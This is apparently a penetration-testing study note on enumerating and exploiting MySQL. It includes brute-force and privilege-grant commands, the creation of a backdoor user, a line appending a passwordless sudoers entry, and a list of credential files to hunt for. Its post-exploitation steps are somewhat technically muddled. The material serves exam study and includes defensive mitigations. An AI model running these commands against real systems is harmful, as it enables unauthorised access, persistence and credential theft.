```markdown
---
tags:
  - cpts
  - penetration-testing
  - mysql-enumeration
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# MySQL Enumeration

> **🎯 Objective:** Learn how to enumerate and exploit MySQL databases during a penetration test.

---

## 📋 Overview

MySQL is an open-source SQL relational database management system developed and supported by Oracle. A database is simply a structured collection of data organized for easy use and retrieval. The database system can quickly process large amounts of data with high performance.

**Key Characteristics:**
- **Port 3306**: Default MySQL port
- **Protocol**: MySQL native protocol over TCP
- **Authentication**: Username/password based
- **Default Users**: root, mysql
- **File Extension**: .sql files (e.g., wordpress.sql)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
sudo nmap -p3306 --script=mysql* target_ip
```

### Service-Specific Enumeration
```bash
mysql -u root -h target_ip -p
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Default Credentials | Unauthorized access to the database | High |
| Weak Passwords | Easy-to-guess passwords for users | Medium |
| Information Disclosure | Version information, database names exposed | Low |
| Excessive Privileges | Users with unnecessary permissions | High |
| Configuration Issues | Dangerous settings enabled | High |
| Network Exposure | MySQL accessible from external networks | High |

### Misconfiguration Checklist
- [ ] Port 3306 open to the internet
- [ ] Default credentials in use
- [ ] Weak password policies
- [ ] Information disclosure via version information
- [ ] Excessive privileges assigned to users

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Default Credentials
```bash
mysql -u root -h target_ip -p
```

### Attack Vector 2: Weak Passwords
```bash
hydra -L userlist.txt -P passlist.txt mysql://target_ip
```

### Attack Vector 3: Information Disclosure
```bash
nmap -p3306 --script=mysql-info target_ip
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
mysql -u root -h target_ip -p
SELECT User, Host FROM mysql.user;
GRANT ALL PRIVILEGES ON *.* TO 'user'@'%';
FLUSH PRIVILEGES;
```

### Persistence & Lateral Movement
```bash
# Create a new user with elevated privileges
CREATE USER 'new_user'@'%' IDENTIFIED BY 'password';
GRANT ALL PRIVILEGES ON *.* TO 'new_user'@'%';

# Add the new user to sudoers file on Linux (if applicable)
echo "new_user ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers
```

---

## 🗺️ Exam Mental Model

```text
MySQL Enumeration -> Initial Reconnaissance -> Service-Specific Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] MySQL Enumeration Rule of Thumb
> Always verify default credentials and weak passwords before attempting more advanced attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Default Credentials | Intrusion detection systems (IDS) monitoring for login attempts with common usernames | Enforce strong password policies, disable unused accounts |
| Weak Passwords | Brute force attack detection logs | Use multi-factor authentication, enforce complex passwords |
| Information Disclosure | Network scanning tools like nmap | Disable unnecessary services, restrict access to sensitive information |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Always check for default credentials and weak password patterns.
> 2. Use nmap scripts to gather detailed service information.
> 3. Exploit configuration issues like open ports and exposed data.

---

## 🔗 Related Topics

- [[MySQL Security]]
- [[Database Enumeration Techniques]]
- [[Penetration Testing MySQL]]

---

## 🧪 Practice

- [ ] HTB Room: MySQL Enumeration
- [ ] CTF Challenge: SQL Injection
- [ ] Reproduce exploit manually without tools
```